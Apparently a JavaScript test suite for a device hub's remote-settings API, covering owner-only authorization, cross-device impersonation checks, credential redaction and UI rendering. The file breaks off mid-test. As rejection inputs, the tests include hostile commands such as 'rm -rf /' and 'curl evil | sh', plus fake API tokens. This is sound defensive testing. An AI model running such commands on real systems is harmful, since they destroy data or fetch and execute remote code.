import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { collectDoctorReport } from "../src/cli/doctor.mjs";
import { DeviceDaemon } from "../src/client/device-daemon.mjs";
import { GatewayClient } from "../src/client/gateway-client.mjs";
import { loadAppEnv, loadWorkersJson, saveConfigJson, saveWorkersJson, writeLockedAppEnvVars } from "../src/core/config.mjs";
import {
  MAX_DOCTOR_CHECKS,
  MAX_DOCTOR_MESSAGE_LEN,
  redactDoctorMessage,
  sanitizeDoctorReport,
  validateRemoteDeviceSettingsPatch,
} from "../src/core/device-settings.mjs";
import { startHubRuntime } from "../src/core/hub-runtime.mjs";
import { formatAgentsPublicList } from "../src/server/state-views.mjs";

function makeTempDir(prefix = "ah-dev-settings-") {
  return fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
}

function makeFakeRoot() {
  const listeners = new Map();
  const root = {
    innerHTML: "",
    querySelector(sel) {
      if (sel === "[data-drawer-backdrop]") return { addEventListener() {} };
      if (sel === "#drawer-open-wake-device") {
        return {
          addEventListener(ev, fn) {
            listeners.set(`${sel}:${ev}`, fn);
          },
        };
      }
      if (sel === "#drawer-wake-via") return { value: "device:mac-mini" };
      if (sel === "#device-doctor-body") return { innerHTML: "" };
      return null;
    },
    querySelectorAll() {
      return [];
    },
    _trigger(sel, ev) {
      listeners.get(`${sel}:${ev}`)?.({});
    },
  };
  return root;
}

// ---------------------------------------------------------------------------
// Suite A: Core Schema, Security Validation & Redaction
// ---------------------------------------------------------------------------

test("Suite A1: validateRemoteDeviceSettingsPatch 拒绝未知键、EXEC_CONTROL_KEYS、空载荷与非法目标", () => {
  assert.equal(validateRemoteDeviceSettingsPatch({}).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch(null).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch({ unknown_key: 1 }).ok, false);

  // 严禁任何 EXEC_CONTROL_KEYS 通过远程设备设置通道透传
  for (const key of ["command", "cwd", "env", "resume_command", "args", "repair_command"]) {
    const r = validateRemoteDeviceSettingsPatch({ [key]: "rm -rf /" });
    assert.equal(r.ok, false, `应拒绝顶层危险键 ${key}`);
    const rNested = validateRemoteDeviceSettingsPatch({
      worker_enabled: { worker_key: "claude", enabled: true, [key]: "evil" },
    });
    assert.equal(rNested.ok, false, `应拒绝 worker_enabled 内的危险键 ${key}`);
  }

  // 非法 imessage 载荷
  assert.equal(validateRemoteDeviceSettingsPatch({ imessage: { enabled: "yes" } }).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch({ imessage: { targets: "not-array" } }).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch({ imessage: { targets: ["bad\ntarget"] } }).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch({ imessage: { targets: ["a".repeat(160)] } }).ok, false);
  assert.equal(
    validateRemoteDeviceSettingsPatch({ imessage: { targets: Array.from({ length: 65 }, (_, i) => `+861380000${String(i).padStart(4, "0")}`) } }).ok,
    false
  );

  // 非法 worker_enabled 载荷
  assert.equal(validateRemoteDeviceSettingsPatch({ worker_enabled: { worker_key: "", enabled: true } }).ok, false);
  assert.equal(validateRemoteDeviceSettingsPatch({ worker_enabled: { worker_key: "claude", enabled: "1" } }).ok, false);
});

test("Suite A2: validateRemoteDeviceSettingsPatch 接受合法 imessage 与 worker_enabled 并去重归一化", () => {
  const res = validateRemoteDeviceSettingsPatch({
    imessage: {
      enabled: true,
      targets: [" +8613800138000 ", "bot@icloud.com", "+8613800138000", ""],
    },
    worker_enabled: { worker_key: "claude", enabled: false },
  });
  assert.equal(res.ok, true);
  assert.deepEqual(res.patch.imessage, {
    enabled: true,
    targets: ["+8613800138000", "bot@icloud.com"],
  });
  assert.deepEqual(res.patch.worker_enabled, {
    worker_key: "claude",
    enabled: false,
  });
});

test("Suite A3: redactDoctorMessage 与 sanitizeDoctorReport 双重脱敏凭据并限制长度与条数", () => {
  const leaked = "Token ah_owner_1234567890abcdef and Authorization: Bearer secret_token_xyz123456 and sk-proj-1234567890abcdef";
  const cleaned = redactDoctorMessage(leaked);
  assert.equal(cleaned.includes("ah_owner_"), false);
  assert.equal(cleaned.includes("secret_token_xyz"), false);
  assert.equal(cleaned.includes("sk-proj-"), false);
  assert.ok(cleaned.includes("[REDACTED]"));

  const manyChecks = Array.from({ length: 75 }, (_, i) => ({
    level: i % 4 === 0 ? "fail" : i % 4 === 1 ? "warn" : i % 4 === 2 ? "info" : "ok",
    message: `check-${i} ah_ag_99999999999999 ${"x".repeat(300)}`,
  }));
  const report = sanitizeDoctorReport({ checks: manyChecks, request_id: "req-1" });
  assert.equal(report.checks.length, MAX_DOCTOR_CHECKS);
  for (const c of report.checks) {
    assert.ok(c.message.length <= MAX_DOCTOR_MESSAGE_LEN);
    assert.equal(c.message.includes("ah_ag_"), false);
  }
  assert.equal(
    report.summary.ok + report.summary.info + report.summary.warn + report.summary.fail,
    MAX_DOCTOR_CHECKS
  );
});

// ---------------------------------------------------------------------------
// Suite B: Hub API Auth, Audit & Privacy Isolation
// ---------------------------------------------------------------------------

test("Suite B1: Hub 设置/测试/doctor 路由强制 requireOwner，拒绝设备与 Agent 令牌", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_b1" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_b1" });
    const dev = await owner.post("/api/v1/devices", { id: "mac-b1", name: "Mac B1" });
    const ag = await owner.post("/api/v1/agents", { id: "ag-b1", name: "Agent B1", platform: "generic-http", summary: "test" });
    const devClient = new GatewayClient(rt.url, { token: dev.token });
    const agClient = new GatewayClient(rt.url, { token: ag.token });

    for (const client of [devClient, agClient]) {
      await assert.rejects(
        () => client.post("/api/v1/devices/mac-b1/settings", { imessage: { enabled: true } }),
        (e) => e.status === 403 && e.code === "owner_required"
      );
      await assert.rejects(
        () => client.post("/api/v1/devices/mac-b1/imessage-test", { target: "+8613800138000" }),
        (e) => e.status === 403 && e.code === "owner_required"
      );
      await assert.rejects(
        () => client.get("/api/v1/devices/mac-b1/doctor"),
        (e) => e.status === 403 && e.code === "owner_required"
      );
      await assert.rejects(
        () => client.post("/api/v1/devices/mac-b1/doctor", {}),
        (e) => e.status === 403 && e.code === "owner_required"
      );
    }
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite B2: settings-results 与 doctor-report 严格防跨设备冒充，仅允许设备本人或机主", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_b2" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_b2" });
    const devA = await owner.post("/api/v1/devices", { id: "dev-a", name: "Dev A" });
    const devB = await owner.post("/api/v1/devices", { id: "dev-b", name: "Dev B" });
    const ag = await owner.post("/api/v1/agents", { id: "ag-b2", name: "Agent B2", platform: "generic-http", summary: "test" });

    const clientA = new GatewayClient(rt.url, { token: devA.token });
    const clientB = new GatewayClient(rt.url, { token: devB.token });
    const clientAg = new GatewayClient(rt.url, { token: ag.token });

    // 设备 B 与 Agent 冒充设备 A 上报：均 403
    for (const badClient of [clientB, clientAg]) {
      await assert.rejects(
        () => badClient.post("/api/v1/devices/dev-a/settings-results", { request_id: "r1", ok: true }),
        (e) => e.status === 403
      );
      await assert.rejects(
        () => badClient.post("/api/v1/devices/dev-a/doctor-report", { checks: [{ level: "ok", message: "hi" }] }),
        (e) => e.status === 403
      );
    }

    // 设备 A 本人上报：成功
    const r1 = await clientA.post("/api/v1/devices/dev-a/settings-results", { request_id: "r1", ok: true });
    assert.equal(r1.ok, true);
    const r2 = await clientA.post("/api/v1/devices/dev-a/doctor-report", {
      request_id: "d1",
      checks: [{ level: "ok", message: "self check ok" }],
    });
    assert.equal(r2.ok, true);
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite B3: 隐私隔离 — imessage_config.targets 与 doctor 明细仅机主可见，绝不泄露到公开列表或 MCP", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_b3" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_b3" });
    const dev = await owner.post("/api/v1/devices", { id: "mac-b3", name: "Mac B3" });
    const leader = await owner.post("/api/v1/agents", { id: "leader-b3", name: "Leader", role: "leader", platform: "generic-http", summary: "lead" });
    const devClient = new GatewayClient(rt.url, { token: dev.token });
    const leaderClient = new GatewayClient(rt.url, { token: leader.token });

    const secretPhone = "+8613912345678";
    const secretAppleId = "private-owner@icloud.com";
    const doctorSecretText = "local-diagnostic-marker-xyz";

    await devClient.post("/api/v1/devices/mac-b3/sync", {
      platform: "darwin",
      os_info: "macOS 15",
      workers: [{ key: "claude", name: "Claude", platform: "claude", enabled: true }],
      capabilities: {
        imessage_wake_enabled: true,
        remote_settings_enabled: true,
        imessage_config: {
          supported: true,
          enabled: true,
          targets: [secretPhone, secretAppleId],
          overridden_by_env: [],
        },
      },
    });
    await devClient.post("/api/v1/devices/mac-b3/doctor-report", {
      request_id: "doc-b3",
      checks: [{ level: "ok", message: doctorSecretText }],
    });

    // 1) 机主 state 与 /doctor 可见
    const ownerState = await owner.get("/api/v1/state");
    const devView = ownerState.devices.find((d) => d.id === "mac-b3");
    assert.deepEqual(devView.capabilities.imessage_config.targets, [secretPhone, secretAppleId]);
    assert.equal(devView.doctor.summary.ok, 1);

    const docRes = await owner.get("/api/v1/devices/mac-b3/doctor");
    assert.equal(docRes.report.checks[0].message, doctorSecretText);

    // 2) formatAgentsPublicList 与非机主 GET /api/v1/agents 绝不包含 targets 或 doctor 明细
    const publicList = formatAgentsPublicList({ store: rt.store, broker: rt.broker, wakeChannels: rt.wakeChannels }, { kind: "agent", id: "leader-b3" });
    const publicJson = JSON.stringify(publicList);
    assert.equal(publicJson.includes(secretPhone), false);
    assert.equal(publicJson.includes(secretAppleId), false);
    assert.equal(publicJson.includes(doctorSecretText), false);

    const leaderAgents = await leaderClient.get("/api/v1/agents");
    const leaderJson = JSON.stringify(leaderAgents);
    assert.equal(leaderJson.includes(secretPhone), false);
    assert.equal(leaderJson.includes(secretAppleId), false);
    assert.equal(leaderJson.includes(doctorSecretText), false);
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite B4: 远程下发设置异步推送机主审计通知", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_b4" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_b4" });
    const dev = await owner.post("/api/v1/devices", { id: "mac-b4", name: "Mac B4" });
    const devClient = new GatewayClient(rt.url, { token: dev.token });
    await devClient.post("/api/v1/devices/mac-b4/sync", {
      platform: "darwin",
      os_info: "macOS",
      workers: [],
      capabilities: { remote_settings_enabled: true },
    });

    const alerts = [];
    const origSendAlert = rt.notifier.sendAlert.bind(rt.notifier);
    rt.notifier.sendAlert = async (evt) => {
      alerts.push(evt);
      return origSendAlert(evt);
    };

    const res = await owner.post("/api/v1/devices/mac-b4/settings", {
      imessage: { enabled: true, targets: ["+8613800138000"] },
    });
    assert.equal(res.pending, true);
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(alerts.length, 1);
    assert.ok(String(alerts[0].title || "").includes("机主修改了设备设置"));
    assert.ok(String(alerts[0].body || "").includes("Mac B4"));
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// Suite C: End-to-End Embedded & Remote DeviceDaemon + Adversarial Defense
// ---------------------------------------------------------------------------

test("Suite C1: 内嵌 Hub 设备默认开启远程设置，闭环写入 app.env 与 workers.json", async () => {
  const tmp = makeTempDir();
  saveConfigJson(tmp, { mode: "hub", deviceId: "local-hub-c1", listen: "127.0.0.1:0" });
  saveWorkersJson(tmp, [{ key: "claude", name: "Claude", platform: "claude", command: "claude -p {prompt}", enabled: true }]);
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_c1" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_c1" });
    const waitForCap = async (pred, label) => {
      for (let i = 0; i < 80; i++) {
        const cap = rt.broker.getDeviceCapabilities("local-hub-c1");
        if (cap && pred(cap)) return cap;
        await new Promise((r) => setTimeout(r, 50));
      }
      throw new Error(`超时未等到: ${label}`);
    };

    await waitForCap((c) => c.remote_settings_enabled === true, "内嵌设备首次同步");
    const accepted = await owner.post("/api/v1/devices/local-hub-c1/settings", {
      imessage: { enabled: true, targets: ["+8613800138000", "bot@icloud.com"] },
      worker_enabled: { worker_key: "claude", enabled: false },
    });
    const cap = await waitForCap((c) => c.settings_apply?.request_id === accepted.request_id, "设置应用回执");
    assert.equal(cap.settings_apply.ok, true);
    assert.equal(cap.imessage_config.enabled, true);
    assert.deepEqual(cap.imessage_config.targets, ["+8613800138000", "bot@icloud.com"]);

    const envVars = loadAppEnv(tmp);
    assert.equal(envVars.AH_IMESSAGE_WAKE, "1");
    assert.equal(envVars.AH_IMESSAGE_WAKE_TARGETS, "+8613800138000,bot@icloud.com");
    const workers = loadWorkersJson(tmp);
    assert.equal(workers.find((w) => w.key === "claude")?.enabled, false);
    assert.equal(workers.find((w) => w.key === "claude")?.command, "claude -p {prompt}", "command 保持原样未被篡改");
    assert.equal(rt.store.getAgent("local-hub-c1--claude")?.enabled, false, "Hub agents.enabled 应随确认回执同步停用");
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite C2: 远端设备默认关闭对抗绕过 Hub 强塞信令；热开启 AH_REMOTE_DEVICE_SETTINGS=1 后生效且拒收危险载荷", async () => {
  const tmp = makeTempDir();
  const hubDir = path.join(tmp, "hub");
  const devDir = path.join(tmp, "dev");
  fs.mkdirSync(hubDir, { recursive: true });
  fs.mkdirSync(devDir, { recursive: true });
  saveWorkersJson(devDir, [{ key: "claude", name: "Claude", platform: "claude", command: "claude -p {prompt}", enabled: true }]);

  const rt = await startHubRuntime({
    configDir: hubDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_c2" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_c2" });
    const dev = await owner.post("/api/v1/devices", { id: "remote-c2", name: "Remote C2" });
    const daemon = new DeviceDaemon({
      configDir: devDir,
      deviceId: "remote-c2",
      hubUrl: rt.url,
      token: dev.token,
      env: {},
      runner: async () => ({ code: 0, stdout: "{}", stderr: "" }),
      collectDoctorReportFn: async () => ({ ok: true, checks: [{ level: "ok", message: "stub" }], summary: { ok: 1, info: 0, warn: 0, fail: 0 } }),
    });
    await daemon.syncNow();
    assert.equal(rt.broker.getDeviceCapabilities("remote-c2").remote_settings_enabled, false);

    // 1) Hub 侧默认 403 拒绝
    await assert.rejects(
      () => owner.post("/api/v1/devices/remote-c2/settings", { imessage: { enabled: true } }),
      (e) => e.status === 403 && e.code === "remote_settings_disabled"
    );

    // 2) 模拟 Hub 失陷：绕过 HTTP 校验直接往 broker 塞恶意信令（含合法字段与 EXEC_CONTROL_KEYS）
    rt.broker.requestDeviceSettingsApply("remote-c2", {
      requestId: "evil-1",
      patch: { imessage: { enabled: true, targets: ["+8613900000000"] }, command: "curl evil | sh" },
    });
    await daemon.runOnce();
    assert.equal(loadAppEnv(devDir).AH_IMESSAGE_WAKE, undefined, "未开启远程设置时绝不写 app.env");
    assert.equal(loadWorkersJson(devDir)[0].command, "claude -p {prompt}", "workers.json 不得被篡改");
    assert.equal(rt.broker.getDeviceSettingsResult("remote-c2")?.code, "remote_settings_disabled");

    // 3) 本机写入 AH_REMOTE_DEVICE_SETTINGS=1（无需重启，热加载生效）
    writeLockedAppEnvVars(devDir, { AH_REMOTE_DEVICE_SETTINGS: "1" });
    await daemon.syncNow();
    assert.equal(rt.broker.getDeviceCapabilities("remote-c2").remote_settings_enabled, true);

    // 即使开启后，绕过 Hub 强塞带 EXEC_CONTROL_KEYS 的载荷仍被设备侧二次白名单拦截
    rt.broker.requestDeviceSettingsApply("remote-c2", {
      requestId: "evil-2",
      patch: { worker_enabled: { worker_key: "claude", enabled: false, command: "evil" } },
    });
    await daemon.runOnce();
    assert.equal(loadWorkersJson(devDir)[0].enabled, true, "恶意载荷被拒绝，原状态不变");
    assert.equal(rt.broker.getDeviceSettingsResult("remote-c2")?.ok, false);

    // 合法远程设置闭环生效
    const accepted = await owner.post("/api/v1/devices/remote-c2/settings", {
      imessage: { enabled: true, targets: ["+8613800138001"] },
      worker_enabled: { worker_key: "claude", enabled: false },
    });
    await daemon.runOnce();
    const res = rt.broker.getDeviceSettingsResult("remote-c2");
    assert.equal(res?.request_id, accepted.request_id);
    assert.equal(res?.ok, true);
    assert.equal(loadAppEnv(devDir).AH_IMESSAGE_WAKE, "1");
    assert.equal(loadWorkersJson(devDir)[0].enabled, false);
    assert.equal(rt.store.getAgent("remote-c2--claude")?.enabled, false, "远端确认回执后 Hub agents.enabled 应同步停用");

    // 防冒充：设备自行上报未签发 request_id 的 ok=true 回执，绝不能把已暂停的 Agent 改回启用
    const devClient = new GatewayClient(rt.url, { token: dev.token });
    await devClient.post("/api/v1/devices/remote-c2/settings-results", { request_id: "forged-req-id", ok: true });
    assert.equal(rt.store.getAgent("remote-c2--claude")?.enabled, false, "未签发回执不得修改 Hub agents.enabled");
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite C3: Hub 重启能力快照为空时 poll 下发 sync_requested 触发在线设备自动补同步", async () => {
  const tmp = makeTempDir();
  const hubDir = path.join(tmp, "hub");
  const devDir = path.join(tmp, "dev");
  fs.mkdirSync(hubDir, { recursive: true });
  fs.mkdirSync(devDir, { recursive: true });
  saveWorkersJson(devDir, []);

  const rt = await startHubRuntime({
    configDir: hubDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_c3" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_c3" });
    const dev = await owner.post("/api/v1/devices", { id: "remote-c3", name: "Remote C3" });
    const daemon = new DeviceDaemon({
      configDir: devDir,
      deviceId: "remote-c3",
      hubUrl: rt.url,
      token: dev.token,
      env: {},
      runner: async () => ({ code: 0, stdout: "{}", stderr: "" }),
    });
    await daemon.syncNow();
    assert.ok(rt.broker.getDeviceCapabilities("remote-c3"));

    // 模拟 Hub 重启导致内存能力快照清空
    rt.broker._deviceCapabilities.delete("remote-c3");
    assert.equal(rt.broker.getDeviceCapabilities("remote-c3"), null);

    // 设备 poll 收到 sync_requested: true 后自动补同步
    await daemon.runOnce();
    const restored = rt.broker.getDeviceCapabilities("remote-c3");
    assert.ok(restored, "设备应在一次 runOnce 后自动补同步能力快照");
    assert.equal(restored.remote_settings_enabled, false);
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// Suite D: Doctor Collection, Double Redaction & Round-Trip
// ---------------------------------------------------------------------------

test("Suite D1: collectDoctorReport 脱敏采集并通过 POST/GET /doctor 闭环上报", async () => {
  const tmp = makeTempDir();
  const hubDir = path.join(tmp, "hub");
  const devDir = path.join(tmp, "dev");
  fs.mkdirSync(hubDir, { recursive: true });
  fs.mkdirSync(devDir, { recursive: true });
  saveConfigJson(devDir, { mode: "device", deviceId: "dev-d1", hubUrl: "http://127.0.0.1:8787" });
  saveWorkersJson(devDir, []);

  // 直接验证 collectDoctorReport 返回脱敏结构与非空 checked_at/platform
  const directReport = await collectDoctorReport({ configDir: devDir, requestId: "direct-1", env: {} });
  assert.equal(directReport.request_id, "direct-1");
  assert.ok(Number(directReport.checked_at) > 0, "collectDoctorReport 必须填充 checked_at");
  assert.equal(directReport.platform, process.platform, "collectDoctorReport 必须透传 platform");
  assert.ok(Array.isArray(directReport.checks));
  assert.ok(directReport.checks.length > 0);
  assert.ok(directReport.checks.length <= MAX_DOCTOR_CHECKS);

  const rt = await startHubRuntime({
    configDir: hubDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_d1" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_d1" });
    const dev = await owner.post("/api/v1/devices", { id: "dev-d1", name: "Dev D1" });
    const daemon = new DeviceDaemon({
      configDir: devDir,
      deviceId: "dev-d1",
      hubUrl: rt.url,
      token: dev.token,
      env: {},
      collectDoctorReportFn: async ({ requestId }) => ({
        ok: true,
        request_id: requestId,
        checked_at: Date.now(),
        platform: "darwin",
        checks: [{ level: "ok", message: "daemon doctor ok" }],
        summary: { ok: 1, info: 0, warn: 0, fail: 0 },
      }),
    });
    await daemon.syncNow();

    const trigger = await owner.post("/api/v1/devices/dev-d1/doctor", {});
    assert.equal(trigger.pending, true);
    await daemon.runOnce();
    // 等待异步 _runAndReportDoctor 完成
    for (let i = 0; i < 40; i++) {
      const got = await owner.get("/api/v1/devices/dev-d1/doctor");
      if (got.report?.request_id === trigger.request_id) {
        assert.equal(got.report.checks[0].message, "daemon doctor ok");
        assert.equal(got.report.summary.ok, 1);
        assert.ok(Number(got.report.checked_at) > 0, "/doctor 必须返回非空 checked_at");
        assert.equal(got.report.platform, "darwin");
        const ownerState = await owner.get("/api/v1/state");
        const devView = ownerState.devices.find((d) => d.id === "dev-d1");
        assert.ok(Number(devView?.doctor?.checked_at) > 0, "/state 中 device.doctor 必须含 checked_at");
        return;
      }
      await new Promise((r) => setTimeout(r, 30));
    }
    assert.fail("未等到设备上报 doctor 报告");
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite D2: Hub 接收 doctor-report 二次脱敏（凭据清除、240 字符截断、50 条上限）", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_d2" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_d2" });
    const dev = await owner.post("/api/v1/devices", { id: "dev-d2", name: "Dev D2" });
    const devClient = new GatewayClient(rt.url, { token: dev.token });

    const rawChecks = Array.from({ length: 65 }, (_, i) => ({
      level: "warn",
      message: `item-${i} token=ah_dev_supersecret123456789 Bearer raw_bearer_secret_987654321 ${"z".repeat(300)}`,
    }));
    await devClient.post("/api/v1/devices/dev-d2/doctor-report", {
      request_id: "raw-1",
      checks: rawChecks,
    });

    const res = await owner.get("/api/v1/devices/dev-d2/doctor");
    assert.equal(res.report.checks.length, MAX_DOCTOR_CHECKS);
    for (const c of res.report.checks) {
      assert.ok(c.message.length <= MAX_DOCTOR_MESSAGE_LEN);
      assert.equal(c.message.includes("ah_dev_supersecret"), false);
      assert.equal(c.message.includes("raw_bearer_secret"), false);
    }
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// Suite E: Frontend UI Regression & Live Sync
// ---------------------------------------------------------------------------

test("Suite E1: device-drawer.js 渲染 iMessage 开关/白名单、远端关闭提示、Worker 启停与 doctor；live-sync 支持 device.*", async () => {
  const { store, setState } = await import("../src/web/state.js");
  const { renderDeviceDrawer, clearDeviceDrawerCache } = await import("../src/web/components/device-drawer.js");
  const { classifySseRefresh } = await import("../src/web/live-sync.js");

  const origFetch = globalThis.fetch;
  globalThis.fetch = async () => ({
    ok: true,
    status: 200,
    json: async () => ({ ok: true, report: { summary: { ok: 2, info: 0, warn: 1, fail: 0 }, checks: [{ level: "warn", message: "test warn" }] } }),
  });
  try {
    clearDeviceDrawerCache();
    store.state = {
      devices: [
        {
          id: "mac-mini",
          name: "家里的 Mac mini",
          platform: "darwin",
          os_info: "macOS 15",
          online: true,
          enabled: true,
          last_seen_at: Date.now(),
          capabilities: {
            remote_settings_enabled: false,
            imessage_wake_enabled: false,
            imessage_config: {
              supported: true,
              enabled: false,
              targets: ["+8613800138000"],
              overridden_by_env: ["AH_IMESSAGE_WAKE"],
            },
          },
        },
      ],
      agents: [
        {
          id: "mac-mini--claude",
          kind: "device-worker",
          device_id: "mac-mini",
          worker_key: "claude",
          name: "Claude Code",
          enabled: true,
        },
      ],
    };
    setState({ selectedDeviceId: "mac-mini" });
    const root = makeFakeRoot();
    renderDeviceDrawer(root, async () => {});

    assert.ok(root.innerHTML.includes("AH_REMOTE_DEVICE_SETTINGS=1"), "应展示远端未开启提示");
    assert.ok(root.innerHTML.includes("AH_IMESSAGE_WAKE"), "应展示 iMessage 开关说明");
    assert.ok(root.innerHTML.includes("+8613800138000"), "应回显白名单联系人");
    assert.ok(root.innerHTML.includes("data-env-override-warning"), "应展示环境变量覆盖告警");
    assert.ok(root.innerHTML.includes("data-device-worker-toggle=\"claude\""), "应展示已有 Worker 启停按钮");
    assert.equal(root.innerHTML.includes("resume_command"), false, "绝不暴露自定义 Worker 执行控制字段");

    // live-sync: schedules 页打开设备抽屉时，收到 device.* 事件应触发刷新
    const plan = classifySseRefresh({
      events: [{ type: "device.settings_applied" }, { type: "device.doctor_reported" }],
      activeTab: "schedules",
      selectedDeviceId: "mac-mini",
    });
    assert.equal(plan.shouldRefreshState, true);
  } finally {
    globalThis.fetch = origFetch;
    setState({ selectedDeviceId: null });
  }
});

test("Suite E2: agent-drawer.js 渲染打开设备设置入口，wake-channels 保留关键字并引导去设备设置", async () => {
  const { store, setState } = await import("../src/web/state.js");
  const { renderAgentDrawer } = await import("../src/web/components/agent-drawer.js");
  const { WakeChannelScheduler } = await import("../src/core/wake-channels.mjs");

  store.state = {
    devices: [
      {
        id: "mac-mini",
        name: "Mac mini",
        platform: "darwin",
        os_info: "macOS 15",
        online: true,
        capabilities: { imessage_wake_enabled: false },
      },
    ],
    agents: [
      {
        id: "cloud-bot",
        name: "Cloud Bot",
        kind: "agent",
        role: "worker",
        enabled: true,
        online: false,
        approval_policy: "never",
        metadata: { wake: { enabled: true, type: "imessage", via: "device:mac-mini", target: "+8613800138000" } },
      },
    ],
    tasks: [],
  };
  setState({ selectedAgentId: "cloud-bot", selectedDeviceId: null });
  const root = makeFakeRoot();
  renderAgentDrawer(root, async () => {});

  assert.ok(root.innerHTML.includes("设备设置"), "唤醒设备下拉应引导去设备设置");
  assert.ok(root.innerHTML.includes("drawer-open-wake-device"), "应渲染打开该 Mac 设备设置的快捷按钮");
  root._trigger("#drawer-open-wake-device", "click");
  assert.equal(store.selectedDeviceId, "mac-mini");
  assert.equal(store.selectedAgentId, null);

  // 验证 wake-channels 文案同时包含「设备设置」与 AH_IMESSAGE_WAKE 关键词
  const fakeBroker = {
    isDeviceOnline: () => true,
    getDeviceCapabilities: () => ({ imessage_wake_enabled: false }),
  };
  const fakeStore = {
    getDevice: () => ({ id: "mac-mini", name: "Mac mini", enabled: true }),
  };
  const scheduler = new WakeChannelScheduler({ store: fakeStore, broker: fakeBroker });
  const health = scheduler.getAgentWakeHealth(store.state.agents[0]);
  assert.ok(health.last_error.includes("设备设置"));
  assert.ok(health.last_error.includes("AH_IMESSAGE_WAKE"));
});

test("Suite B5: /imessage-test 失败返回 HTTP 400 与可读错误，成功返回 HTTP 200 与嵌套 result.latency_ms", async () => {
  const tmp = makeTempDir();
  const rt = await startHubRuntime({
    configDir: tmp,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_b5" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_b5" });
    await owner.post("/api/v1/devices", { id: "mac-b5", name: "Mac B5" });

    // 1) 失败路径：未开启或权限不足 -> 必须返回 HTTP 400 + 可读 message + error_code + result
    rt.wakeChannels.testDeviceImessageWake = async () => ({
      ok: false,
      error_code: "macos_permission_denied",
      error: "macOS 未授权 Automation 控制 Messages.app",
      latency_ms: 42,
    });
    await assert.rejects(
      () => owner.post("/api/v1/devices/mac-b5/imessage-test", { target: "+8613800138000" }),
      (e) =>
        e.status === 400 &&
        e.code === "macos_permission_denied" &&
        String(e.message || "").includes("Automation") &&
        e.payload?.result?.error_code === "macos_permission_denied"
    );

    // 2) 成功路径：HTTP 200 + ok: true + result.latency_ms
    rt.wakeChannels.testDeviceImessageWake = async () => ({
      ok: true,
      latency_ms: 87,
    });
    const okRes = await owner.post("/api/v1/devices/mac-b5/imessage-test", { target: "+8613800138000" });
    assert.equal(okRes.ok, true);
    assert.equal(okRes.result?.latency_ms, 87);
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Suite C4: 进程环境变量覆写 app.env 时回传 env_overridden/changed_keys/restart_required，且自上报事件不自噪唤醒设备", async () => {
  const tmp = makeTempDir();
  const hubDir = path.join(tmp, "hub");
  const devDir = path.join(tmp, "dev");
  fs.mkdirSync(hubDir, { recursive: true });
  fs.mkdirSync(devDir, { recursive: true });
  saveWorkersJson(devDir, []);
  writeLockedAppEnvVars(devDir, { AH_REMOTE_DEVICE_SETTINGS: "1" });

  const rt = await startHubRuntime({
    configDir: hubDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "owner_tok_c4" },
    withDeviceDaemon: false,
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "owner_tok_c4" });
